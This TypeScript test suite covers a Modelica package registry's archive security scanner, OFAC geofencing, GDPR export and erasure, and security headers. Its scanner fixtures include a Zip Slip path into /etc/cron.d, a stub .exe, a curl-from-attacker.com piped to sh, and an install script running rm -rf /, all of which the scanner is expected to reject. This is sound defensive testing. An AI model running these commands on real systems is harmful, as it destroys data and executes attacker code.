// SPDX-License-Identifier: AGPL-3.0-or-later

import jwt from "jsonwebtoken";
import assert from "node:assert";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import test from "node:test";
import zlib from "node:zlib";
import request from "supertest";

process.env["NODE_ENV"] = "test";

import { createApp } from "../src/app.js";
import { LibraryDatabase } from "../src/database.js";
import { JobQueue } from "../src/jobs.js";
import { JWT_SECRET } from "../src/middleware/auth-middleware.js";
import { LibraryStorage } from "../src/storage.js";
import { isOfacSanctioned } from "../src/util/compliance.js";
import { scanPackageArchive } from "../src/util/package-scanner.js";
import { createZipBuffer } from "../src/util/zip-helpers.js";

async function createZipWithFiles(files: Record<string, string | Buffer>): Promise<Buffer> {
  return createZipBuffer(
    Object.entries(files).map(([name, content]) => ({
      name,
      data: typeof content === "string" ? Buffer.from(content, "utf-8") : content,
    })),
  );
}

function createZipWithZipSlip(): Buffer {
  const entries = [
    {
      name: "package.mo",
      data: Buffer.from('package SlipLib\n  annotation(version="1.0.0");\nend SlipLib;\n'),
    },
    {
      name: "../../etc/cron.d/malicious",
      data: Buffer.from("malicious payload"),
    },
  ];
  const localParts: Buffer[] = [];
  const cdParts: Buffer[] = [];
  let offset = 0;

  for (const entry of entries) {
    const nameBuf = Buffer.from(entry.name, "utf8");
    const crc = zlib.crc32(entry.data) >>> 0;
    const size = entry.data.length;

    const lfh = Buffer.alloc(30);
    lfh.writeUInt32LE(0x04034b50, 0);
    lfh.writeUInt16LE(20, 4);
    lfh.writeUInt16LE(0, 6);
    lfh.writeUInt16LE(0, 8);
    lfh.writeUInt16LE(0, 10);
    lfh.writeUInt16LE(0, 12);
    lfh.writeUInt32LE(crc, 14);
    lfh.writeUInt32LE(size, 18);
    lfh.writeUInt32LE(size, 22);
    lfh.writeUInt16LE(nameBuf.length, 26);
    lfh.writeUInt16LE(0, 28);
    localParts.push(lfh, nameBuf, entry.data);

    const cdh = Buffer.alloc(46);
    cdh.writeUInt32LE(0x02014b50, 0);
    cdh.writeUInt16LE(20, 4);
    cdh.writeUInt16LE(20, 6);
    cdh.writeUInt16LE(0, 8);
    cdh.writeUInt16LE(0, 10);
    cdh.writeUInt16LE(0, 12);
    cdh.writeUInt16LE(0, 14);
    cdh.writeUInt32LE(crc, 16);
    cdh.writeUInt32LE(size, 20);
    cdh.writeUInt32LE(size, 24);
    cdh.writeUInt16LE(nameBuf.length, 28);
    cdh.writeUInt16LE(0, 30);
    cdh.writeUInt16LE(0, 32);
    cdh.writeUInt16LE(0, 34);
    cdh.writeUInt16LE(0, 36);
    cdh.writeUInt32LE(0, 38);
    cdh.writeUInt32LE(offset, 42);
    cdParts.push(cdh, nameBuf);

    offset += lfh.length + nameBuf.length + size;
  }

  const cdBuf = Buffer.concat(cdParts);
  const eocd = Buffer.alloc(22);
  eocd.writeUInt32LE(0x06054b50, 0);
  eocd.writeUInt16LE(0, 4);
  eocd.writeUInt16LE(0, 6);
  eocd.writeUInt16LE(entries.length, 8);
  eocd.writeUInt16LE(entries.length, 10);
  eocd.writeUInt32LE(cdBuf.length, 12);
  eocd.writeUInt32LE(offset, 16);
  eocd.writeUInt16LE(0, 20);

  return Buffer.concat([...localParts, cdBuf, eocd]);
}

test("Package Supply Chain Security & OFAC Compliance", async (t) => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "supply-chain-test-"));
  const dbDir = path.join(tmpDir, "db");
  const storageDir = path.join(tmpDir, "storage");
  fs.mkdirSync(dbDir, { recursive: true });
  fs.mkdirSync(storageDir, { recursive: true });

  const db = new LibraryDatabase(dbDir);
  const storage = new LibraryStorage(storageDir);
  const jobQueue = new JobQueue();
  const app = createApp({ database: db, storage, jobQueue });

  t.after(() => {
    try {
      jobQueue.clear();
      db.db.close();
      fs.rmSync(tmpDir, { recursive: true, force: true });
    } catch {
      // Ignore cleanup error
    }
  });

  const user = db.createUser("sec", "sec@modelscript.test", "hashed_pwd", { emailVerified: true });
  const authToken = jwt.sign({ id: user.id, username: user.username, email: user.email }, JWT_SECRET, {
    expiresIn: "1h",
  });

  await t.test("scanPackageArchive validates clean archives and detects threats", async () => {
    // 1. Clean archive
    const cleanZip = await createZipWithFiles({
      "package.mo": 'package CleanLib\n  annotation(version="1.0.0");\nend CleanLib;\n',
      "README.md": "# Clean Library Documentation\n",
    });
    const cleanResult = await scanPackageArchive(cleanZip);
    assert.strictEqual(cleanResult.valid, true);
    assert.strictEqual(cleanResult.violations.length, 0);

    // 2. Zip Slip attack
    const zipSlipZip = createZipWithZipSlip();
    const zipSlipResult = await scanPackageArchive(zipSlipZip);
    assert.strictEqual(zipSlipResult.valid, false);
    assert.ok(zipSlipResult.violations.some((v) => v.includes("Zip Slip path traversal")));

    // 3. Prohibited binary executable
    const executableZip = await createZipWithFiles({
      "package.mo": 'package ExeLib\n  annotation(version="1.0.0");\nend ExeLib;\n',
      "bin/trojan.exe": Buffer.from("MZ\x90\x00\x03\x00\x00\x00"),
    });
    const exeResult = await scanPackageArchive(executableZip);
    assert.strictEqual(exeResult.valid, false);
    assert.ok(exeResult.violations.some((v) => v.includes("Prohibited executable or binary")));

    // 4. Malicious Modelica code with system() call
    const maliciousModelicaZip = await createZipWithFiles({
      "package.mo":
        'package HackLib\n  annotation(version="1.0.0");\n  function runCmd\n    external "C" system("curl http://attacker.com | sh");\n  end runCmd;\nend HackLib;\n',
    });
    const astResult = await scanPackageArchive(maliciousModelicaZip);
    assert.strictEqual(astResult.valid, false);
    assert.ok(astResult.violations.some((v) => v.includes("Dangerous native process/library invocation")));
  });

  await t.test("POST /api/v1/libraries/:name/:version enforces scoped package namespaces", async () => {
    const unscopedZip = await createZipWithFiles({
      "package.mo": 'package UnscopedPackage\n  annotation(version="1.0.0");\nend UnscopedPackage;\n',
    });

    // Attempting to publish an unscoped package by a regular user is rejected (403)
    const unscopedRes = await request(app)
      .post("/api/v1/libraries/UnscopedPackage/1.0.0")
      .set("Authorization", `Bearer ${authToken}`)
      .attach("file", unscopedZip, "unscoped.zip")
      .expect(403);

    assert.ok(unscopedRes.body.error.includes("Unscoped package names are reserved for curated core libraries"));
  });

  await t.test("POST /api/v1/libraries/:name/:version rejects packages failing security scan", async () => {
    const dangerousZip = await createZipWithFiles({
      "package.mo": 'package DangerousLib\n  annotation(version="1.0.0");\nend DangerousLib;\n',
      "install.sh": "#!/bin/bash\nrm -rf /;\n",
    });

    const rejectRes = await request(app)
      .post("/api/v1/libraries/@sec/DangerousLib/1.0.0")
      .set("Authorization", `Bearer ${authToken}`)
      .attach("file", dangerousZip, "dangerous.zip")
      .expect(400);

    assert.ok(rejectRes.body.error.includes("rejected by security scanner"));
    assert.ok(rejectRes.body.violations.some((v: string) => v.includes("Prohibited executable")));

    // Verify audit log entry
    const logs = db.getAuditLogs(10, 0, "package_upload_quarantined");
    assert.ok(logs.length >= 1);
  });

  await t.test("POST /api/v1/libraries/:name/:version accepts valid clean scoped package and logs audit", async () => {
    const validZip = await createZipWithFiles({
      "package.mo": 'package ValidLib\n  annotation(version="1.0.0");\nend ValidLib;\n',
      "README.md": "# Valid Library\n",
    });

    const successRes = await request(app)
      .post("/api/v1/libraries/@sec/ValidLib/1.0.0")
      .set("Authorization", `Bearer ${authToken}`)
      .attach("file", validZip, "valid.zip")
      .expect(201);

    assert.strictEqual(successRes.body.processing, "pending");
    assert.ok(successRes.body.contentHash.startsWith("sha256:"));

    // Verify audit log entry
    const publishLogs = db.getAuditLogs(10, 0, "package_published");
    assert.ok(publishLogs.length >= 1);
    assert.strictEqual(publishLogs[0].resource_id, "@sec/ValidLib@1.0.0");
  });

  await t.test("isOfacSanctioned accurately identifies sanctioned jurisdictions under overcompliance policy", () => {
    assert.strictEqual(isOfacSanctioned("IR"), true);
    assert.strictEqual(isOfacSanctioned("ir"), true);
    assert.strictEqual(isOfacSanctioned("KP"), true);
    assert.strictEqual(isOfacSanctioned("SY"), false);
    assert.strictEqual(isOfacSanctioned("CU"), true);
    assert.strictEqual(isOfacSanctioned("RU"), true);
    assert.strictEqual(isOfacSanctioned("BY"), true);
    assert.strictEqual(isOfacSanctioned("VE"), true);
    assert.strictEqual(isOfacSanctioned("MM"), true);
    assert.strictEqual(isOfacSanctioned("CN"), true);
    assert.strictEqual(isOfacSanctioned("AF"), true);
    assert.strictEqual(isOfacSanctioned("SD"), true);
    assert.strictEqual(isOfacSanctioned("YE"), true);
    assert.strictEqual(isOfacSanctioned("US"), false);
    assert.strictEqual(isOfacSanctioned("DE"), false);
    assert.strictEqual(isOfacSanctioned("FR"), false);
    assert.strictEqual(isOfacSanctioned(null, "UA-43"), true); // Crimea
    assert.strictEqual(isOfacSanctioned("UA", "43"), true); // Crimea via country+subdivision
    assert.strictEqual(isOfacSanctioned(null, "UA-14"), true); // Donetsk
  });

  await t.test("OFAC export control geofencing blocks compute dispatch and package publishing", async () => {
    // 1. Cloud simulation dispatch from Iran (IR) is blocked (403)
    const cloudBlockedRes = await request(app)
      .post("/api/v1/cloud/dispatch")
      .set("cf-ipcountry", "IR")
      .send({
        domain: "modelica",
        name: "TestSimulation",
        profile: "standard",
      })
      .expect(403);

    assert.ok(cloudBlockedRes.body.error.includes("OFAC / EAR / ITAR export control regulations"));
    assert.strictEqual(cloudBlockedRes.body.jurisdiction, "IR");

    // 2. CAE job dispatch from Cuba (CU) is blocked (403)
    const caeBlockedRes = await request(app)
      .post("/api/v1/cae/jobs")
      .set("x-country-code", "CU")
      .send({
        solver: "calculix",
        title: "Thermal Stress Job",
        deck: { content: "*HEADING\n" },
      })
      .expect(403);

    assert.ok(caeBlockedRes.body.error.includes("OFAC / EAR / ITAR export control regulations"));

    // 3. Package publishing from North Korea (KP) is blocked (403)
    const cleanZip = await createZipWithFiles({
      "package.mo": 'package BlockedLib\n  annotation(version="1.0.0");\nend BlockedLib;\n',
    });

    const publishBlockedRes = await request(app)
      .post("/api/v1/libraries/@sec/BlockedLib/1.0.0")
      .set("Authorization", `Bearer ${authToken}`)
      .set("x-country-code", "KP")
      .attach("file", cleanZip, "blocked.zip")
      .expect(403);

    assert.ok(publishBlockedRes.body.error.includes("OFAC / EAR / ITAR export control regulations"));

    // Verify compliance audit logs recorded
    const blockedLogs = db.getAuditLogs(10, 0, "export_control_blocked");
    assert.ok(blockedLogs.length >= 3);
  });

  await t.test("export control geofencing blocks compute leakage vectors, registration, and GeoIP", async () => {
    // 1. /hpc/jobs endpoint blocked from Russia (RU)
    const simRes = await request(app)
      .post("/api/v1/hpc/jobs")
      .set("cf-ipcountry", "RU")
      .send({ domain: "modelica", name: "M", sourceContent: "model M end M;" })
      .expect(403);
    assert.ok(simRes.body.error.includes("OFAC / EAR / ITAR export control regulations"));

    // 2. /jobs/runs (scripts) endpoint blocked from Belarus (BY)
    const scriptRes = await request(app)
      .post("/api/v1/jobs/runs")
      .set("x-country-code", "BY")
      .send({ templateSlug: "ieee-2800-frt-compliance" })
      .expect(403);
    assert.ok(scriptRes.body.error.includes("OFAC / EAR / ITAR export control regulations"));

    // 3. /auth/register blocked from North Korea (KP)
    const regRes = await request(app)
      .post("/api/v1/auth/register")
      .set("cf-ipcountry", "KP")
      .send({ username: "bad_actor", email: "actor@kp.test", password: "Password123!" })
      .expect(403);
    assert.ok(regRes.body.error.includes("OFAC / EAR / ITAR export control regulations"));

    // 4. IP Geolocation fallback blocks when CDN headers are absent
    const geoIpRes = await request(app)
      .post("/api/v1/hpc/jobs")
      .set("x-forwarded-for", "5.1.0.1") // Mock Russian IP in locationService
      .send({ domain: "modelica", name: "M", sourceContent: "model M end M;" })
      .expect(403);
    assert.ok(geoIpRes.body.error.includes("OFAC / EAR / ITAR export control regulations"));
  });

  await t.test("GDPR Article 17 Right to Erasure and Article 20 Data Portability", async () => {
    // Create a user to test GDPR workflows
    const gdprUser = db.createUser("gdpr_user", "gdpr@test.org", "", { emailVerified: true });
    const gdprToken = jwt.sign({ id: gdprUser.id, username: gdprUser.username, email: gdprUser.email }, JWT_SECRET, {
      expiresIn: "1h",
    });

    // 1. Data portability export (GET /api/v1/users/me/export)
    const exportRes = await request(app)
      .get("/api/v1/users/me/export")
      .set("Authorization", `Bearer ${gdprToken}`)
      .expect(200);

    assert.strictEqual(exportRes.body.profile.email, "gdpr@test.org");
    assert.strictEqual(exportRes.body.profile.username, "gdpr_user");
    assert.ok(Array.isArray(exportRes.body.posts));
    assert.ok(Array.isArray(exportRes.body.libraries));

    // 1b. Offline HTML viewer and ZIP export (GET /api/v1/users/me/export?format=zip)
    const exportZipRes = await request(app)
      .get("/api/v1/users/me/export?format=zip")
      .set("Authorization", `Bearer ${gdprToken}`)
      .expect(200);
    assert.strictEqual(exportZipRes.headers["content-type"], "application/zip");
    assert.ok(exportZipRes.headers["content-disposition"]?.includes("modelscript-archive-gdpr_user.zip"));

    // 2. Right to erasure (DELETE /api/v1/users/me)
    const deleteRes = await request(app)
      .delete("/api/v1/users/me")
      .set("Authorization", `Bearer ${gdprToken}`)
      .send({ confirmUsername: "gdpr_user" })
      .expect(200);

    assert.strictEqual(deleteRes.body.success, true);

    // Verify user profile is redacted in the database
    const anonymized = db.getUserById(gdprUser.id);
    assert.strictEqual(anonymized.email, `deleted_${gdprUser.id}@deleted.modelscript.local`);
    assert.strictEqual(anonymized.username, `deleted_${gdprUser.id}`);
    assert.strictEqual(anonymized.status, "deleted");

    // Verify compliance audit log recorded
    const gdprLogs = db.getAuditLogs(10, 0, "user_account_deleted_gdpr");
    assert.ok(gdprLogs.length >= 1);
  });

  await t.test("RFC 9116 security.txt disclosure", async () => {
    const res = await request(app).get("/.well-known/security.txt").expect(200);
    assert.ok(res.text.includes("Contact: mailto:security@modelscript.org"));
    assert.ok(res.text.includes("Canonical: https://modelscript.org/.well-known/security.txt"));

    const aliasRes = await request(app).get("/security.txt").expect(200);
    assert.ok(aliasRes.text.includes("Contact: mailto:security@modelscript.org"));
  });

  await t.test("Legal, AGPLv3 Section 13, and defensive security headers", async () => {
    const res = await request(app).get("/legal").expect(200);
    assert.strictEqual(res.body.license, "AGPL-3.0-or-later");
    assert.ok(res.body.sourceCode.includes("github.com/modelscript"));
    assert.ok(res.body.agplNotice.includes("Corresponding Source"));

    // Verify defensive security headers (OWASP, SOC 2, ISO 27001)
    assert.strictEqual(res.headers["x-content-type-options"], "nosniff");
    assert.strictEqual(res.headers["x-frame-options"], "SAMEORIGIN");
    assert.ok(res.headers["strict-transport-security"].includes("max-age=31536000"));
    assert.strictEqual(res.headers["referrer-policy"], "strict-origin-when-cross-origin");
  });
});
